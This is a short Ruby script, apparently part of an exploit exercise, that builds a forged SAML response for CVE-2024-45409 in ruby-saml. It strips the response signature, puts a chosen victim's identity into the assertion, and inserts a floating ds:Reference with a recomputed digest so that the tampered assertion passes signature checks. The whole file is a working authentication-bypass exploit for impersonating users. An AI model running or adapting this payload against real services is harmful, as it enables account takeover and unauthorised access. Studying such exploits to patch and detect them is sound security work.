# CVE-2024-45409 signature-wrapping payload builder (see CASE.md). Genuine SAMLResponse at /in.xml, victim in ENV.
require 'nokogiri'; require 'digest'; require 'base64'
DS='http://www.w3.org/2000/09/xmldsig#'; A='urn:oasis:names:tc:SAML:2.0:assertion'; P='urn:oasis:names:tc:SAML:2.0:protocol'
ENC_SHA256='http://www.w3.org/2001/04/xmlenc#sha256'
ns={'a'=>A,'ds'=>DS,'p'=>P}
victim=ENV['VICTIM']
doc=Nokogiri::XML(File.read('/in.xml'))
root=doc.root
rs=root.at_xpath('./ds:Signature',ns); rs.remove if rs                 # drop the response-level signature
ass=doc.at_xpath('//a:Assertion',ns); assid=ass['ID']
ass.at_xpath('.//a:Subject/a:NameID',ns).content=victim               # impersonate: victim NameID in the single assertion
# forged floating ds:Reference inside samlp:Extensions, placed before Status => first //ds:Reference in the document
ext=Nokogiri::XML::Node.new('samlp:Extensions',doc); ext.add_namespace_definition('samlp',P)
ext << Nokogiri::XML.fragment(%Q{<ds:Reference xmlns:ds="#{DS}" URI="##{assid}"><ds:Transforms><ds:Transform Algorithm="http://www.w3.org/2000/09/xmldsig#enveloped-signature"/><ds:Transform Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/></ds:Transforms><ds:DigestMethod Algorithm="#{ENC_SHA256}"/><ds:DigestValue>PLACEHOLDER</ds:DigestValue></ds:Reference>})
root.at_xpath('./p:Status',ns).add_previous_sibling(ext)
# compute the digest exactly as ruby-saml will: parse the current document, remove the FIRST ds:Signature, canonicalize //*[@ID=assid]
SAVE=Nokogiri::XML::Node::SaveOptions::AS_XML
d2=Nokogiri::XML(doc.to_xml(save_with: SAVE))
d2.at_xpath('//ds:Signature',ns).remove
h=d2.at_xpath("//*[@ID='#{assid}']")
dig=Base64.strict_encode64(Digest::SHA256.digest(h.canonicalize(Nokogiri::XML::XML_C14N_EXCLUSIVE_1_0)))
doc.at_xpath('//p:Extensions/ds:Reference/ds:DigestValue',ns).content=dig
STDOUT.write(doc.to_xml(save_with: SAVE))
